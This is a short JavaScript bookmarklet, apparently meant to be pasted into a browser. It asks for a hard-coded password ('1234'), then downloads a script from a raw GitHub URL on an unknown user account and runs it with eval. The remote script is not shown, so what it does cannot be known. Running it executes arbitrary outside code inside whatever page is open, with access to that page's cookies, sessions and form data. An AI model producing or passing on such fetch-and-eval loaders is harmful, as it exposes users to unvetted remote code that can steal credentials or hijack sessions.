javascript:(async()=>{
try{
if(prompt("Password?")!=="1234"){alert("Wrong password");return;}
const u="https://raw.githubusercontent.com/packcombo568-beep/script/main/script.js";
eval(await (await fetch(u)).text());
}catch(e){alert("Error: "+e.message)}
})();
